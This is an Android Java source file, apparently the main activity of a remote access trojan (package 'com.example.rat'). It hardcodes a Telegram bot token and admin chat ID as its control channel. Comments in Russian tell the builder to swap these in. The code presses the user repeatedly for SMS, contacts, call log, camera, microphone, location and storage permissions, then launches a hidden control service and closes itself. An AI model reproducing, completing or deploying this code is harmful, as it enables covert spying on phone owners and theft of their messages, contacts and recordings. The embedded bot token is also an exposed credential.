package com.example.rat;

import android.Manifest;
import android.app.Activity;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.widget.Toast;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {

    // === ВШИТЫЕ ЗНАЧЕНИЯ — ЗАМЕНИ ПЕРЕД СБОРКОЙ ===
    private static final String BOT_TOKEN = "9125866033:AAEGurPASUin_6FZBQnZd2gZunDkDDVn4rA";
    private static final String ADMIN_CHAT_ID = "7693430711";
    // =============================================

    private static final String[] NEEDED = {
        Manifest.permission.INTERNET,
        Manifest.permission.ACCESS_FINE_LOCATION,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.READ_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.SEND_SMS,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.CAMERA,
        Manifest.permission.RECORD_AUDIO,
        Manifest.permission.READ_EXTERNAL_STORAGE,
        Manifest.permission.WRITE_EXTERNAL_STORAGE,
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.RECEIVE_BOOT_COMPLETED
    };

    private int attempts = 0;
    private boolean launched = false;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        // Сохраняем вшитые значения в prefs — их читает ControlService
        SharedPreferences prefs = getSharedPreferences("rat", MODE_PRIVATE);
        prefs.edit()
            .putString("token", BOT_TOKEN)
            .putString("chat", ADMIN_CHAT_ID)
            .apply();

        ensurePermissionsAndStart();
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (!launched && allGranted()) {
            launchAndFinish();
        }
    }

    private void ensurePermissionsAndStart() {
        List<String> missing = new ArrayList<>();
        for (String p : NEEDED) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED)
                missing.add(p);
        }
        // POST_NOTIFICATIONS на Android 13+
        if (Build.VERSION.SDK_INT >= 33) {
            String notif = "android.permission.POST_NOTIFICATIONS";
            if (checkSelfPermission(notif) != PackageManager.PERMISSION_GRANTED)
                missing.add(notif);
        }

        if (missing.isEmpty()) {
            launchAndFinish();
            return;
        }

        if (attempts < 3) {
            attempts++;
            requestPermissions(missing.toArray(new String[0]), 100 + attempts);
        } else {
            Toast.makeText(this,
                "Открываю настройки — выдай разрешения вручную",
                Toast.LENGTH_LONG).show();
            openAppSettings();
        }
    }

    private boolean allGranted() {
        for (String p : NEEDED) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) return false;
        }
        if (Build.VERSION.SDK_INT >= 33) {
            String notif = "android.permission.POST_NOTIFICATIONS";
            if (checkSelfPermission(notif) != PackageManager.PERMISSION_GRANTED) return false;
        }
        return true;
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] perms, int[] res) {
        super.onRequestPermissionsResult(code, perms, res);
        ensurePermissionsAndStart();
    }

    private void launchAndFinish() {
        if (launched) return;
        launched = true;
        Intent i = new Intent(this, ControlService.class);
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i);
        else startService(i);
        Toast.makeText(this, "Запущено", Toast.LENGTH_SHORT).show();
        finish();
    }

    private void openAppSettings() {
        try {
            Intent i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
            i.setData(Uri.parse("package:" + getPackageName()));
            startActivity(i);
        } catch (Exception e) {
            Toast.makeText(this, "Не открылось: " + e.getMessage(), Toast.LENGTH_SHORT).show();
        }
    }
}
